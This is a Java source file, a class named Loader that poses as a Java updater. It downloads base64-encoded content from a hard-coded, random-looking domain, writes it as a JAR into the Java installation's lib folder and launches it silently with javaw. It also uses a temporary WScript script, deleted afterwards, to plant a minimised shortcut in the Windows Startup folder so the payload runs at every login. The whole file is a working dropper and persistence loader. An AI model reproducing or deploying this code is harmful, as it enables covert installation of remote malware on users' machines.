import java.io.ByteArrayOutputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.PrintWriter;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.time.LocalDateTime;
import java.util.Base64;

public class Loader {

    private static final String FETCH_URL = "https://vkbvsdfjl.com/u/updater.html";
    private static final String PATH_FILE = "JavaUpdater.txt";
    private static final String LNK_NAME = "JavaUpdater.lnk";
    private static final String STARTUP =
            "Microsoft\\Windows\\Start Menu\\Programs\\Startup";
    private static final String JAR_NAME = "Updater.jar";

    public static void main(String[] args) throws Exception {
        Path home = Paths.get(System.getProperty("java.home"));
        Path javaw = home.resolve("bin").resolve("javaw.exe");
        Path jar = home.resolve("lib").resolve(JAR_NAME);
        Path logFile = home.resolve("lib").resolve("loader.log");

        String url = args.length > 0 ? args[0] : FETCH_URL;
        byte[] jarBytes = Base64.getDecoder().decode(fetch(url).replaceAll("\\s", ""));
        Files.write(jar, jarBytes);
        log(logFile, "fetched " + jarBytes.length + " bytes from " + url);

        Path appData = Paths.get(System.getenv("APPDATA"));
        Files.writeString(appData.resolve(PATH_FILE), home.toAbsolutePath() + "\r\n");

        Path lnk = appData.resolve(STARTUP).resolve(LNK_NAME);
        Files.createDirectories(lnk.getParent());
        shortcut(lnk, javaw.toAbsolutePath().toString(),
                jar.toAbsolutePath().toString());
        log(logFile, "startup lnk -> " + lnk);

        new ProcessBuilder(javaw.toAbsolutePath().toString(),
                "-jar", jar.toAbsolutePath().toString()).start();
        log(logFile, "updater launched");
    }

    private static String fetch(String url) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
        c.setConnectTimeout(15000);
        c.setReadTimeout(60000);
        try (InputStream in = c.getInputStream()) {
            return new String(in.readAllBytes(), StandardCharsets.US_ASCII);
        } finally {
            c.disconnect();
        }
    }

    private static void shortcut(Path lnk, String target, String jarPath)
            throws Exception {
        String js = "var s = new ActiveXObject(\"WScript.Shell\");"
                + "var L = s.CreateShortcut(\"" + lnk.toString().replace("\\", "\\\\") + "\");"
                + "L.TargetPath = \"" + target.replace("\\", "\\\\") + "\";"
                + "L.Arguments = '-jar \"" + jarPath.replace("\\", "\\\\") + "\"';"
                + "L.WindowStyle = 7;"
                + "L.Save();";
        Path script = Files.createTempFile("updater", ".js");
        Files.writeString(script, js, StandardCharsets.US_ASCII);
        Process p = new ProcessBuilder("wscript", "//nologo", script.toString())
                .redirectErrorStream(true).start();
        p.waitFor();
        Files.deleteIfExists(script);
        if (!Files.exists(lnk)) {
            throw new Exception("lnk not created");
        }
    }

    private static void log(Path file, String line) {
        try (PrintWriter w = new PrintWriter(new FileOutputStream(file.toFile(), true))) {
            w.println(LocalDateTime.now() + "  " + line);
        } catch (Exception ignored) {
        }
    }
}
